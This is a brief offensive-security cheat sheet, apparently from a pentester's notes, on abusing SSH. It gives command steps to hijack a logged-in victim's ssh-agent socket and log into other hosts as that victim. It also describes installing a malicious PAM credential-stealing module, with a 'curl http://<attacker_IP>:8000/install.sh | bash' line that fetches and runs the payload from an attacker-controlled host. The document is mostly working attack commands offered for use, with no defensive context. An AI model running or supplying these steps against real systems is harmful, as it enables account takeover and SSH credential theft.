## SSH Hijacking for public key authentication

SSH Hijacking:
1. Determine process id of the user on the victim host: `ps aux | grep sshd`
2. Determine the SSH_AUTH_SOCK environment variable for the sshd PID: `grep SSH_AUTH_SOCK /proc/<PID>/environ`
3. Hijack the target's ssh-agent's socket: 

``` bash
SSH_AUTH_SOCK=/tmp/ssh-XXXXXXX/agent.XXXX ssh-add -l
```
4. We log into the remote system our victim is logged into as the target: `ssh remotesystem -l victim`


## SSH Credential Theft As Root
We can install a malicious PAM module to forward our SSH connection attempts to a server we control
Install: 
``` bash
git clone https://github.com/mthbernardes/sshLooter.git
```

Host ssh looter directory on attacker machine:
`python3 -m http.server`

Then install onto the victim machine (run the following on victim):
```bash
curl http://<attacker_IP>:8000/install.sh | bash
```
Now our victim machine should automatically start capturing hashes of connecting SSH hosts